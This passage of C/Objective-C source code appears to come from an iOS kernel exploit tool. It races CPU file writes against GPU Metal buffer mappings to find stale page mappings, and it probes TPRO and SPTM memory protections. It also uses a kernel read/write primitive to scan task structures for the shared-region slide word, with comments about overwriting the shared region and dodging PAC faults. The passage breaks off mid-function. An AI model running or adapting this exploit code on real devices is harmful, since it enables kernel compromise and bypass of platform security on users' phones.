                               pwriteDoneNs >= commitStartNs &&
                               pwriteDoneNs <= commitDoneNs) {
                        fl_fs_note_fail_delta(dstart);
                        unsigned long n = atomic_fetch_add_explicit(
                            &gFL_FsStaleMid, 1, memory_order_relaxed) + 1;
                        if (n <= 12 &&
                            atomic_fetch_add_explicit(
                                &gFL_FsMidLogged, 1,
                                memory_order_relaxed) < 12)
                            fl_log("v1.11 fsweep MID-CANDIDATE n=%lu attempt=%d "
                                   "delay_ns=%lld delta_start_ns=%lld "
                                   "delta_end_ns=%lld", n, next, d_ns,
                                   (long long)(pwriteDoneNs - commitStartNs),
                                   (long long)(pwriteDoneNs - commitDoneNs));
                    } else {
                        atomic_fetch_add_explicit(&gFL_FsEarlyPost, 1,
                                                  memory_order_relaxed);
                        if (atomic_fetch_add_explicit(
                                &gFL_FsLogCount, 1,
                                memory_order_relaxed) < 8)
                            fl_log("v1.11 fsweep early-fail attempt=%d "
                                   "delay_ns=%lld", next, d_ns);
                    }
                }
                b = nil;
            }
        }
        while (atomic_load_explicit(&gFL_FsPwriteDone,
                                    memory_order_acquire) < next &&
               !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_cpu_relax();
        }
        atomic_store_explicit(&gFL_FsGpuDone, next, memory_order_release);
    }
    return NULL;
}

static void *dbg_dmap_cpu_worker(void *arg)
{
    (void)arg;
    if (!gFL_DebugReady || !gFL_DebugMap || !gFL_DebugFd || !gFL_DebugBuf ||
        !gFL_DebugSize || !gPageSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed))
            fl_sleep_ms(1);
        return NULL;
    }
    const size_t pg = gPageSize;
    const size_t npages = gFL_DebugSize / pg;
    unsigned long attempts = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        attempts++;
        int pgidx = (int)((attempts - 1u) % npages);
        size_t off = (size_t)pgidx * pg;
        /* Ensure the target page is faulted back as XNU_USER_DEBUG. */
        sigjmp_buf jb;
        bool faulted = false;
        if (sigsetjmp(jb, 1) == 0) {
            fl_set_debug_jmp(&jb);
            __asm__ volatile("" ::: "memory");
            volatile uint8_t v = gFL_DebugMap[off];
            (void)v;
            fl_set_debug_jmp(NULL);
            faulted = true;
            atomic_fetch_add_explicit(&gFL_DmapFaultOk, 1,
                                      memory_order_relaxed);
        } else {
            unsigned long sb = atomic_fetch_add_explicit(
                &gFL_DmapFaultSigbus, 1, memory_order_relaxed) + 1;
            if (sb == 1)
                fl_log("v1.11 dmap: fault SIGBUS code=%d",
                       atomic_load(&gFL_LastSigcode));
        }
        if (!faulted) { usleep(50); continue; }
        long long d_ns = (long long)(4000u - ((attempts - 1u) % 4001u)) * 50LL;
        atomic_store_explicit(&gFL_DmapPage, pgidx, memory_order_release);
        atomic_store_explicit(&gFL_DmapDelayNs, d_ns, memory_order_release);
        while (atomic_load_explicit(&gFL_DmapGpuWait,
                                    memory_order_acquire) < (int)attempts &&
               !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_cpu_relax();
        }
        if ((d_ns <= 10000 && (attempts % 8u) == 0) ||
            (d_ns > 10000 && (attempts % 32u) == 0))
            fl_log("v1.11 dmap try attempt=%lu delay_ns=%lld", attempts, d_ns);
        fl_dmap_trace_write(attempts, d_ns,
                            atomic_load(&gFL_DmapFaultOk),
                            atomic_load(&gFL_DmapPwriteOk),
                            atomic_load(&gFL_DmapPrimeOk),
                            atomic_load(&gFL_DmapPrimeFail),
                            atomic_load(&gFL_DmapStaleCand));
        atomic_store_explicit(&gFL_DmapGo, (int)attempts,
                              memory_order_release);
        ssize_t wr = pwrite(gFL_DebugFd, gFL_DebugBuf + off, pg, (off_t)off);
        if (wr == (ssize_t)pg) {
            atomic_fetch_add_explicit(&gFL_DmapPwriteOk, 1,
                                      memory_order_relaxed);
            atomic_store_explicit(&gFL_DmapPwriteOkId, (int)attempts,
                                  memory_order_release);
        } else {
            atomic_store_explicit(&gFL_DmapPwriteOkId, -(int)attempts,
                                  memory_order_release);
        }
        atomic_store_explicit(&gFL_DmapPwriteDone, (int)attempts,
                              memory_order_release);
        while (atomic_load_explicit(&gFL_DmapGpuDone,
                                    memory_order_acquire) < (int)attempts &&
               !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_cpu_relax();
        }
        atomic_fetch_add_explicit(&gFL_DmapIters, 1, memory_order_relaxed);
    }
    return NULL;
}

static void *dbg_dmap_gpu_worker(void *arg)
{
    (void)arg;
    id<MTLDevice> device = gMTLDevice;
    if (!device || !gFLGMMU || !gFL_DebugMap || !gFL_DebugSize || !gPageSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed))
            fl_sleep_ms(1);
        return NULL;
    }
    const size_t pg = gPageSize;
    const size_t npages = gFL_DebugSize / pg;
    int next = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        next++;
        atomic_store_explicit(&gFL_DmapGpuWait, next, memory_order_release);
        while (atomic_load_explicit(&gFL_DmapGo, memory_order_acquire) < next &&
               !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_cpu_relax();
        }
        int pgidx = atomic_load_explicit(&gFL_DmapPage, memory_order_acquire);
        long long d_ns = atomic_load_explicit(&gFL_DmapDelayNs,
                                              memory_order_acquire);
        if (pgidx < 0 || (size_t)pgidx >= npages) pgidx = 0;
        size_t off = (size_t)pgidx * pg;
        if (d_ns > 0) fl_busy_wait_ns(d_ns);
        @autoreleasepool {
            uint8_t *p = gFL_DebugMap + off;
            id<MTLBuffer> b =
                [device newBufferWithBytesNoCopy:p
                                          length:pg
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *q, NSUInteger l) {
                (void)q; (void)l;
            }];
            if (!b) {
                atomic_fetch_add_explicit(&gFL_DmapPrimeFail, 1,
                                          memory_order_relaxed);
            } else {
                bool pwriteDoneBefore = atomic_load_explicit(
                    &gFL_DmapPwriteOkId, memory_order_acquire) == next;
                NSError *err = nil;
                BOOL primeOk = [gFLGMMU legacyCopyFrom:b words:pg / 4 error:&err];
                if (primeOk) {
                    atomic_fetch_add_explicit(&gFL_DmapPrimeOk, 1,
                                              memory_order_relaxed);
                    if (pwriteDoneBefore) {
                        unsigned long n = atomic_fetch_add_explicit(
                            &gFL_DmapStaleCand, 1, memory_order_relaxed) + 1;
                        if (n <= 16)
                            fl_log("v1.11 dmap STALE-CANDIDATE n=%lu attempt=%d "
                                   "delay_ns=%lld pwrite_before=1", n, next,
                                   d_ns);
                    } else if (atomic_fetch_add_explicit(
                                   &gFL_DmapLogCount, 1,
                                   memory_order_relaxed) < 8) {
                        fl_log("v1.11 dmap early-pin attempt=%d delay_ns=%lld",
                               next, d_ns);
                    }
                } else {
                    unsigned long n = atomic_fetch_add_explicit(
                        &gFL_DmapPrimeFail, 1, memory_order_relaxed) + 1;
                    if (n == 1 && atomic_exchange_explicit(
                            &gFL_DmapErrLogged, 1, memory_order_relaxed) == 0)
                        fl_log("v1.11 dmap prime failed: %s",
                               err ? err.localizedDescription.UTF8String : "?");
                }
                while (atomic_load_explicit(&gFL_DmapPwriteDone,
                                            memory_order_acquire) < next &&
                       !atomic_load_explicit(&gFL_Stop,
                                             memory_order_relaxed)) {
                    fl_cpu_relax();
                }
                b = nil;
            }
        }
        atomic_store_explicit(&gFL_DmapGpuDone, next, memory_order_release);
    }
    return NULL;
}

static void fl_dmap_type_probe(void)
{
#if SPTM_FL_HAVE_TERMINUS
    if (!gFL_DebugReady || !gFL_DebugMap || !gFL_DebugRWMap ||
        !gFL_DebugPlainMap || !gFLGMMU || !gPageSize || !gMTLDevice ||
        !gFL_DebugFd || !gFL_DebugBuf || !gFL_DebugSize) {
        fl_log("v1.11 dmap-type probe: skipped ready=%d map=%d rw=%d plain=%d gmmu=%d",
               gFL_DebugReady ? 1 : 0, gFL_DebugMap ? 1 : 0,
               gFL_DebugRWMap ? 1 : 0, gFL_DebugPlainMap ? 1 : 0,
               gFLGMMU ? 1 : 0);
        return;
    }
    const size_t pg = gPageSize;
    const size_t words = pg / sizeof(uint32_t);
    uint8_t *maps[3] = { gFL_DebugMap, gFL_DebugRWMap, gFL_DebugPlainMap };
    const char *tags[3] = { "debug-RX", "debug-RW", "plain" };
    uint32_t marker[64];
    for (int i = 0; i < 64; i++) marker[i] = 0x57524954u;
    sigjmp_buf jb;
    bool faulted = false;
    if (sigsetjmp(jb, 1) == 0) {
        fl_set_debug_jmp(&jb);
        __asm__ volatile("" ::: "memory");
        volatile uint8_t v = gFL_DebugRWMap[0];
        (void)v;
        fl_set_debug_jmp(NULL);
        faulted = true;
    } else {
        fl_log("v1.11 dmap-type probe: USER_DEBUG fault SIGBUS code=%d",
               atomic_load(&gFL_LastSigcode));
    }
    fl_log("v1.11 dmap-type probe: start faulted=%d", faulted ? 1 : 0);
    for (int phase = 0; phase < 2; phase++) {
        if (phase == 1) {
            ssize_t wr = pwrite(gFL_DebugFd, gFL_DebugBuf, gFL_DebugSize, 0);
            int wf = fsync(gFL_DebugFd);
            fl_log("v1.11 dmap-type probe: pwrite_all=%zd fsync=%d "
                   "(phase1 expect DEFAULT)", wr, wf);
        }
        for (int mi = 0; mi < 3; mi++) {
            uint8_t *p = maps[mi];
            uint8_t saved[256];
            memcpy(saved, gFL_DebugBuf, sizeof(saved));
            uint32_t origWord = 0;
            memcpy(&origWord, saved, sizeof(origWord));
            @autoreleasepool {
                id<MTLBuffer> b =
                    [gMTLDevice newBufferWithBytesNoCopy:p
                                                     length:pg
                                                    options:MTLResourceStorageModeShared
                                                deallocator:^(void *q, NSUInteger l) {
                    (void)q; (void)l;
                }];
                if (!b) {
                    fl_log("v1.11 dmap-perm phase=%d tag=%s: newBuffer nil",
                           phase, tags[mi]);
                } else {
                    fl_log("v1.11 dmap-perm phase=%d tag=%s: newBuffer ok",
                           phase, tags[mi]);
                    NSError *err = nil;
                    BOOL ok = [gFLGMMU legacyCopyFrom:b words:words error:&err];
                    fl_log("v1.11 dmap-perm phase=%d tag=%s: prime=%s err=%s",
                           phase, tags[mi], ok ? "OK" : "FAIL",
                           err ? err.localizedDescription.UTF8String : "none");
                    BOOL wok = NO;
                    uint32_t after = 0;
                    if (ok) {
                        NSError *werr = nil;
                        wok = [gFLGMMU legacyCopyWordsToBuffer:b
                                                     fromBytes:marker
                                                     wordCount:64
                                                         error:&werr];
                        NSError *verr = nil;
                        BOOL vok = [gFLGMMU legacyCopyFrom:b words:64
                                                      error:&verr];
                        if (vok && gFLGMMU.scratch)
                            memcpy(&after, gFLGMMU.scratch.contents,
                                   sizeof(after));
                    }
                    fl_log("v1.11 dmap-perm phase=%d tag=%s: gpu_write=%d "
                           "after=0x%08x (expect 0x57524954 if writable)",
                           phase, tags[mi], wok ? 1 : 0, after);
                    if (ok) {
                        NSError *rerr = nil;
                        BOOL rok = [gFLGMMU legacyCopyWordsToBuffer:b
                                                           fromBytes:saved
                                                           wordCount:64
                                                               error:&rerr];
                        NSError *v2err = nil;
                        BOOL v2ok = [gFLGMMU legacyCopyFrom:b words:64
                                                       error:&v2err];
                        uint32_t restored = 0;
                        if (v2ok && gFLGMMU.scratch)
                            memcpy(&restored, gFLGMMU.scratch.contents,
                                   sizeof(restored));
                        fl_log("v1.11 dmap-perm phase=%d tag=%s: restore=%d "
                               "val=0x%08x", phase, tags[mi],
                               (rok && restored == origWord) ? 1 : 0, restored);
                    }
                    b = nil;
                }
            }
            usleep(250000);
        }
    }
    fl_log("v1.11 dmap-type probe: done");
#else
    fl_log("v1.11 dmap-type probe: unavailable (no Terminus)");
#endif
}

static void fl_tpro_check_mapping(const char *tag, const char *fteTag,
                                  mach_vm_address_t addr, size_t pg)
{
#if SPTM_FL_HAVE_TERMINUS
    uint8_t *p = (uint8_t *)(uintptr_t)addr;
    if (!p || !pg) return;
    uint64_t entry = 0, flagsWord = 0;
    bool haveEntry = fl_krw_find_map_entry((uint64_t)addr, &entry);
    if (haveEntry) (void)fl_krw_rd64(entry + 0x38, &flagsWord);
    uint64_t refFlags = 0;
    uint8_t *ref = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANON, -1, 0);
    if (ref != MAP_FAILED) {
        uint64_t refEntry = 0;
        if (fl_krw_find_map_entry((uint64_t)ref, &refEntry))
            (void)fl_krw_rd64(refEntry + 0x38, &refFlags);
        munmap(ref, pg);
    }
    fl_log("v1.11 tpro %s: entry=%d entry=0x%llx flags=0x%llx "
           "refFlags=0x%llx xor=0x%llx",
           tag, haveEntry ? 1 : 0, (unsigned long long)entry,
           (unsigned long long)flagsWord,
           (unsigned long long)refFlags,
           (unsigned long long)(flagsWord ^ refFlags));

    sigjmp_buf jb;
    bool faulted = false;
    if (sigsetjmp(jb, 1) == 0) {
        fl_set_debug_jmp(&jb);
        __asm__ volatile("" ::: "memory");
        volatile uint8_t v = p[0];
        p[1] = (uint8_t)(v ^ 0x5a);
        __asm__ volatile("" ::: "memory");
        fl_set_debug_jmp(NULL);
        faulted = true;
    } else {
        fl_log("v1.11 tpro %s: fault SIGBUS/SEGV code=%d addr=0x%llx",
               tag, atomic_load(&gFL_LastSigcode),
               (unsigned long long)atomic_load(&gFL_LastSigaddr));
    }
    fl_log("v1.11 tpro %s: faulted=%d", tag, faulted ? 1 : 0);
    fl_fte_log_va(fteTag, (uint64_t)addr);

    errno = 0;
    int mr = mprotect(p, pg, PROT_READ);
    int me = errno;
    fl_log("v1.11 tpro %s: mprotect(RO)=%d errno=%d", tag, mr, me);
    errno = 0;
    int mr2 = mprotect(p, pg, PROT_READ | PROT_WRITE);
    int me2 = errno;
    fl_log("v1.11 tpro %s: mprotect(RW)=%d errno=%d", tag, mr2, me2);

    if (faulted && gFLGMMU && gMTLDevice) {
        uint8_t saved[256];
        memcpy(saved, p, sizeof(saved));
        uint32_t marker[64];
        for (int i = 0; i < 64; i++) marker[i] = 0x57524954u;
        @autoreleasepool {
            id<MTLBuffer> b =
                [gMTLDevice newBufferWithBytesNoCopy:p
                                              length:pg
                                             options:MTLResourceStorageModeShared
                                         deallocator:^(void *q, NSUInteger l) {
                (void)q; (void)l;
            }];
            fl_log("v1.11 tpro %s: newBuffer=%s", tag, b ? "ok" : "nil");
            if (b) {
                NSError *err = nil;
                BOOL primeOk =
                    [gFLGMMU legacyCopyFrom:b words:pg / 4 error:&err];
                fl_log("v1.11 tpro %s: prime=%s err=%s", tag,
                       primeOk ? "OK" : "FAIL",
                       err ? err.localizedDescription.UTF8String : "none");
                if (primeOk) {
                    NSError *werr = nil;
                    BOOL wok =
                        [gFLGMMU legacyCopyWordsToBuffer:b
                                               fromBytes:marker
                                               wordCount:64
                                                   error:&werr];
                    NSError *verr = nil;
                    BOOL vok =
                        [gFLGMMU legacyCopyFrom:b words:64 error:&verr];
                    uint32_t after = 0;
                    if (vok && gFLGMMU.scratch)
                        memcpy(&after, gFLGMMU.scratch.contents,
                               sizeof(after));
                    fl_log("v1.11 tpro %s: gpu_write=%d after=0x%08x changed=%d "
                           "werr=%s verr=%s",
                           tag, wok ? 1 : 0, after,
                           after == 0x57524954u ? 1 : 0,
                           werr ? werr.localizedDescription.UTF8String : "?",
                           verr ? verr.localizedDescription.UTF8String : "?");
                    if (wok && after == 0x57524954u) {
                        NSError *rerr = nil;
                        BOOL rok =
                            [gFLGMMU legacyCopyWordsToBuffer:b
                                                   fromBytes:saved
                                                   wordCount:64
                                                       error:&rerr];
                        fl_log("v1.11 tpro %s: gpu_restore=%d", tag,
                               rok ? 1 : 0);
                    }
                    b = nil;
                    memcpy(p, saved, sizeof(saved));
                } else {
                    b = nil;
                }
            }
        }
        usleep(100000);
    }
#endif
}

static void fl_tpro_probe(void)
{
#if SPTM_FL_HAVE_TERMINUS
    if (!gFLKRW.active || !gFLKRW.fte_ready || !gPageSize) {
        fl_log("v1.11 tpro probe: skipped krw=%d fte=%d pg=%zu",
               gFLKRW.active ? 1 : 0, gFLKRW.fte_ready ? 1 : 0, gPageSize);
        return;
    }
    fl_install_sigbus_recovery();
    const size_t pg = gPageSize;
    fl_log("v1.11 tpro probe: VM_FLAGS_TPRO=0x%x MAP_TPRO=0x%x",
           (unsigned)VM_FLAGS_TPRO, (unsigned)MAP_TPRO);

    mach_vm_address_t a1 = 0;
    kern_return_t kr1 = mach_vm_allocate(mach_task_self(), &a1,
                                         (mach_vm_size_t)pg,
                                         VM_FLAGS_ANYWHERE | VM_FLAGS_TPRO);
    fl_log("v1.11 tpro probe: mach_vm_allocate(TPRO) kr=%d addr=0x%llx",
           kr1, (unsigned long long)a1);
    if (kr1 == KERN_SUCCESS) {
        fl_tpro_check_mapping("alloc", "tpro-alloc", a1, pg);
        (void)munmap((void *)(uintptr_t)a1, pg);
    }

    mach_vm_address_t a2 = 0;
    kern_return_t kr2 = mach_vm_map(mach_task_self(), &a2,
        (mach_vm_size_t)pg, 0, VM_FLAGS_ANYWHERE | VM_FLAGS_TPRO,
        MACH_PORT_NULL, 0, FALSE,
        VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE,
        VM_INHERIT_DEFAULT);
    fl_log("v1.11 tpro probe: mach_vm_map(TPRO) kr=%d addr=0x%llx",
           kr2, (unsigned long long)a2);
    if (kr2 == KERN_SUCCESS) {
        fl_tpro_check_mapping("map", "tpro-map", a2, pg);
        (void)munmap((void *)(uintptr_t)a2, pg);
    }
    fl_log("v1.11 tpro probe: done");
#else
    fl_log("v1.11 tpro probe: unavailable (no Terminus)");
#endif
}

#if SPTM_FL_HAVE_TERMINUS
typedef struct {
    _Atomic int stop;
    _Atomic uint64_t dataPa;
    _Atomic uint64_t leafPa;
    _Atomic uint32_t dataMax;
    _Atomic uint32_t leafMax;
    _Atomic unsigned long samples;
    _Atomic unsigned long dataHigh;
    _Atomic unsigned long leafHigh;
} fl_lw_ctx_t;

static fl_lw_ctx_t gFL_Lw;

static void fl_lw_note_max(_Atomic uint32_t *slot, uint16_t w)
{
    uint32_t cur = atomic_load_explicit(slot, memory_order_relaxed);
    while (w > cur &&
           !atomic_compare_exchange_weak_explicit(slot, &cur, w,
                                                  memory_order_relaxed,
                                                  memory_order_relaxed)) {}
}

static void *fl_lw_sampler(void *arg)
{
    fl_lw_ctx_t *c = (fl_lw_ctx_t *)arg;
    uint64_t dpa = atomic_load_explicit(&c->dataPa, memory_order_relaxed);
    uint64_t lpa = atomic_load_explicit(&c->leafPa, memory_order_relaxed);
    while (!atomic_load_explicit(&c->stop, memory_order_relaxed)) {
        uint64_t lo = 0;
        if (dpa && fl_krw_fte_raw(dpa, &lo, NULL)) {
            uint16_t w = (uint16_t)(lo & 0xffff);
            atomic_fetch_add_explicit(&c->samples, 1,
                                      memory_order_relaxed);
            fl_lw_note_max(&c->dataMax, w);
            if (w & 0xff00)
                atomic_fetch_add_explicit(&c->dataHigh, 1,
                                          memory_order_relaxed);
        }
        lo = 0;
        if (lpa && fl_krw_fte_raw(lpa, &lo, NULL)) {
            uint16_t w = (uint16_t)(lo & 0xffff);
            fl_lw_note_max(&c->leafMax, w);
            if (w & 0xff00)
                atomic_fetch_add_explicit(&c->leafHigh, 1,
                                          memory_order_relaxed);
        }
    }
    return NULL;
}
#endif

struct fl_dual_ctx {
    uint8_t *base;
    size_t off;
    struct fl_barrier *bar;
    int iters;
    int ok;
    int err;
    int sigs;
    int npages;
};

void *fl_dual_madv_worker(void *arg)
{
    struct fl_dual_ctx *c = (struct fl_dual_ctx *)arg;
    const size_t pg = gPageSize;
    const int npages = c->npages > 0 ? c->npages : 64;
    const size_t span = (size_t)npages * pg;
    for (int i = 0; i < c->iters; i++) {
        if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) break;
        fl_barrier_wait(c->bar);
        if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) break;
        sigjmp_buf jb;
        if (sigsetjmp(jb, 1) == 0) {
            fl_set_debug_jmp(&jb);
            if (madvise(c->base + c->off, span, MADV_DONTNEED) != 0) {
                if (!c->err) c->err = errno;
            } else {
                c->ok++;
            }
            for (int j = 0; j < npages; j++) {
                volatile uint8_t xv = c->base[c->off + (size_t)j * pg];
                (void)xv;
            }
            fl_set_debug_jmp(NULL);
        } else {
            fl_set_debug_jmp(NULL);
            c->sigs++;
            if (!c->err) c->err = EFAULT;
        }
        fl_barrier_wait(c->bar);
    }
    if (atomic_load_explicit(&gFL_ParkAfterReentry, memory_order_acquire)) {
        atomic_fetch_add_explicit(&gFL_ParkedThreads, 1, memory_order_release);
        for (;;) __asm__ volatile("yield");
    }
    return NULL;
}

typedef struct {
    _Atomic int stop;
    _Atomic uint64_t pa;
    _Atomic uint64_t midPa;
    _Atomic uint64_t rootPa;
    _Atomic uint32_t max;
    _Atomic uint32_t midMax;
    _Atomic uint32_t rootMax;
    _Atomic uint32_t oddHighMax;
    _Atomic unsigned long samples;
    _Atomic unsigned long high;
    _Atomic unsigned long oddHigh;
    _Atomic unsigned long midHigh;
    _Atomic unsigned long rootHigh;
    _Atomic unsigned long midOddHigh;
    _Atomic unsigned long rootOddHigh;
} fl_race_obs_t;

static void fl_obs_note(_Atomic uint32_t *mx, _Atomic unsigned long *hi,
                        uint16_t w)
{
    uint32_t cur = atomic_load_explicit(mx, memory_order_relaxed);
    while (w > cur &&
           !atomic_compare_exchange_weak_explicit(mx, &cur, w,
                                                  memory_order_relaxed,
                                                  memory_order_relaxed)) {}
    if (w & 0xff00)
        atomic_fetch_add_explicit(hi, 1, memory_order_relaxed);
}

static void *fl_race_observer(void *arg)
{
    fl_race_obs_t *o = (fl_race_obs_t *)arg;
    uint64_t pa = atomic_load_explicit(&o->pa, memory_order_relaxed);
    uint64_t mpa = atomic_load_explicit(&o->midPa, memory_order_relaxed);
    uint64_t rpa = atomic_load_explicit(&o->rootPa, memory_order_relaxed);
    while (!atomic_load_explicit(&o->stop, memory_order_relaxed)) {
        uint64_t lo = 0;
        if (pa && fl_krw_fte_raw(pa, &lo, NULL)) {
            uint16_t w = (uint16_t)(lo & 0xffff);
            atomic_fetch_add_explicit(&o->samples, 1, memory_order_relaxed);
            uint32_t cur = atomic_load_explicit(&o->max, memory_order_relaxed);
            while (w > cur &&
                   !atomic_compare_exchange_weak_explicit(&o->max, &cur, w,
                                                          memory_order_relaxed,
                                                          memory_order_relaxed)) {}
            if (w & 0xff00) {
                atomic_fetch_add_explicit(&o->high, 1, memory_order_relaxed);
                if ((w & 1) && (w & 0xff00)) {
                    atomic_fetch_add_explicit(&o->oddHigh, 1,
                                              memory_order_relaxed);
                    uint32_t oc = atomic_load_explicit(&o->oddHighMax,
                                                       memory_order_relaxed);
                    while (w > oc &&
                           !atomic_compare_exchange_weak_explicit(
                               &o->oddHighMax, &oc, w,
                               memory_order_relaxed, memory_order_relaxed)) {}
                }
            }
        }
        if (mpa && fl_krw_fte_raw(mpa, &lo, NULL)) {
            uint16_t w = (uint16_t)(lo & 0xffff);
            fl_obs_note(&o->midMax, &o->midHigh, w);
            if ((w & 1) && (w & 0xff00))
                atomic_fetch_add_explicit(&o->midOddHigh, 1,
                                          memory_order_relaxed);
        }
        if (rpa && fl_krw_fte_raw(rpa, &lo, NULL)) {
            uint16_t w = (uint16_t)(lo & 0xffff);
            fl_obs_note(&o->rootMax, &o->rootHigh, w);
            if ((w & 1) && (w & 0xff00))
                atomic_fetch_add_explicit(&o->rootOddHigh, 1,
                                          memory_order_relaxed);
        }
    }
    return NULL;
}

typedef struct {
    _Atomic int stop;
    _Atomic unsigned long iters;
    _Atomic long last_rc;
    _Atomic int last_err;
    _Atomic uint64_t last_start;
} fl_sr_probe_ctx_t;

static void *fl_sr_probe_worker(void *arg)
{
    fl_sr_probe_ctx_t *c = (fl_sr_probe_ctx_t *)arg;
    while (!atomic_load_explicit(&c->stop, memory_order_relaxed)) {
        uint64_t sv = 0;
        errno = 0;
        long rc = syscall(294, &sv);
        int er = errno;
        atomic_fetch_add_explicit(&c->iters, 1, memory_order_relaxed);
        atomic_store_explicit(&c->last_rc, rc, memory_order_relaxed);
        atomic_store_explicit(&c->last_err, er, memory_order_relaxed);
        atomic_store_explicit(&c->last_start, sv, memory_order_relaxed);
    }
    return NULL;
}

static inline uint64_t fl_cntvct(void)
{
    uint64_t v;
    __asm__ volatile("mrs %0, cntvct_el0" : "=r"(v));
    return v;
}

typedef struct {
    _Atomic int go;
    _Atomic int done;
    _Atomic long rc;
    _Atomic int err;
    _Atomic uint64_t start;
    _Atomic uint32_t machPort;
} fl_sr_once_ctx_t;

static void *fl_sr_once_worker(void *arg)
{
    fl_sr_once_ctx_t *c = (fl_sr_once_ctx_t *)arg;
    atomic_store_explicit(&c->machPort,
        (uint32_t)pthread_mach_thread_np(pthread_self()),
        memory_order_release);
    while (!atomic_load_explicit(&c->go, memory_order_acquire) &&
           !atomic_load_explicit(&c->done, memory_order_relaxed)) {
        sched_yield();
    }
    if (atomic_load_explicit(&c->done, memory_order_relaxed)) {
        return NULL;
    }
    uint64_t sv = 0;
    // Raw svc only: after the shared-region overwrite, do not return
    // through the shared-cache libc syscall/errno wrappers.
    long rc = fl_raw_syscall3(294, (long)&sv, 0, 0);
    int er = rc < 0 ? (int)(-rc) : 0;
    atomic_store_explicit(&c->start, sv, memory_order_relaxed);
    atomic_store_explicit(&c->rc, rc, memory_order_relaxed);
    atomic_store_explicit(&c->err, er, memory_order_relaxed);
    atomic_store_explicit(&c->done, 1, memory_order_release);
    if (gFL_RawMsgFd >= 0) FL_RAW_MSG("SRO_DONE\n");
    // Do not return through pthread teardown after the shared-region
    // overwrite: its authenticated teardown path can fault (PAC failure)
    // and kill the process. Park this one helper thread in app code.
    for (;;) __asm__ volatile("yield");
    return NULL;
}

static uint64_t fl_krw_current_task(void)
{
    uint64_t proc = fl_find_self_proc();
    if (!proc) return 0;
    uint64_t rawProcRo = 0, rawTask = 0;
    if (!fl_krw_rd64(proc + 0x18, &rawProcRo)) return 0;
    uint64_t procRo = fl_norm_ptr(rawProcRo);
    if (!procRo || !fl_krw_rd64(procRo + 0x8, &rawTask)) return 0;
    return fl_norm_ptr(rawTask);
}

static bool fl_krw_find_slide_word(uint64_t task, uint64_t *slideOff,
                                   uint32_t *origVal, uint32_t *diag)
{
    typedef void (*getuuid_fn)(unsigned char *);
    getuuid_fn getuuid = (getuuid_fn)dlsym(RTLD_DEFAULT,
                                           "_dyld_get_shared_cache_uuid");
    if (!getuuid || !task) {
        fl_log("v1.11 srreentry: getuuid=%d task=0x%llx",
               getuuid ? 1 : 0, (unsigned long long)task);
        return false;
    }
    unsigned char uuid[16];
    memset(uuid, 0, sizeof(uuid));
    getuuid(uuid);
    int nonzero = 0;
    for (int i = 0; i < 16; i++) nonzero |= uuid[i];
    if (!nonzero) {
        fl_log("v1.11 srreentry: shared cache uuid unavailable");
        return false;
    }
    // The task allocation is 0x6d8 bytes on 24B8156. Reading past the
    // object crosses into an adjacent MTE-tagged allocation and faults.
    enum { SCAN_BYTES = 0x6d8, CHUNK = 0x100 };
    unsigned char buf[SCAN_BYTES];
    memset(buf, 0, sizeof(buf));
    for (size_t off = 0; off < SCAN_BYTES; ) {
        size_t n = SCAN_BYTES - off;
        if (n > CHUNK) n = CHUNK;
        if (krw_kreadbuf(task + off, buf + off, n) != KRWStatusOK) {
            fl_log("v1.11 srreentry: task scan read failed off=0x%zx", off);
            return false;
        }
        off += n;
    }
    int found = -1;
    for (size_t off = 0; off + 16 <= SCAN_BYTES; off++) {
        if (memcmp(buf + off, uuid, 16) == 0) {
            found = (int)off;
            break;
        }
    }
    if (found < 0) {
        fl_log("v1.11 srreentry: uuid not found in task dump");
        return false;
    }
    uint32_t words[5];
    memset(words, 0, sizeof(words));
    for (int i = 0; i < 4; i++) {
        uint64_t va = task + (uint64_t)found - 16 + (uint64_t)i * 4;
        uint64_t raw = 0;
        if (fl_krw_rd64(va & ~7ULL, &raw)) {
            uint32_t w = (va & 4) ? (uint32_t)(raw >> 32) : (uint32_t)raw;
            words[i] = w;
        }
    }
    for (int i = 0; i < 4; i++) diag[i] = words[i];
    // Confirmed on 24B8156 by disassembling vm_shared_region_update_task:
    //   ldr w8,[task,#0x640]; cmn w8,#1
    //   str w9,[task,#0x640]; add x8,task,#0x658 (uuid)
    // so task_shared_region_slide is always uuidOff - 0x18.
    uint64_t slideVa = task + (uint64_t)found - 0x18;
    uint32_t cur = 0;
    {
        uint64_t rv = 0;
        uint64_t a8 = slideVa & ~7ULL;
        if (fl_krw_rd64(a8, &rv)) {
            cur = (slideVa & 4) ? (uint32_t)(rv >> 32) : (uint32_t)rv;
        }
    }
    fl_log("v1.11 srreentry: slideWordOff=0x%llx expectRel=-0x18",
           (unsigned long long)(slideVa - task));
    *slideOff = slideVa;
    *origVal = cur;
    fl_log("v1.11 srreentry: uuidOff=0x%x words=%08x,%08x,%08x,%08x "
           "slideOff=0x%llx slide=0x%08x",
           found, words[0], words[1], words[2], words[3],
           (unsigned long long)slideVa, cur);
    return true;
}

struct fl_reclaim_ctx {
    _Atomic int go;
    _Atomic int stop;
    _Atomic int done;
    _Atomic unsigned long faulted;
    uint8_t *base;
    size_t npages;
    size_t pg;
    size_t twig_pages;
};

static void *fl_reclaim_worker(void *arg)
{
    struct fl_reclaim_ctx *c = (struct fl_reclaim_ctx *)arg;
    while (!atomic_load_explicit(&c->go, memory_order_acquire) &&
           !atomic_load_explicit(&c->stop, memory_order_relaxed)) {
        __asm__ volatile("yield");
    }
    if (atomic_load_explicit(&c->stop, memory_order_relaxed)) {
        atomic_store_explicit(&c->done, 1, memory_order_release);
        return NULL;
    }
    unsigned long n = 0;
    for (size_t i = 0; i < c->npages; i++) {
        if (atomic_load_explicit(&c->stop, memory_order_relaxed)) break;
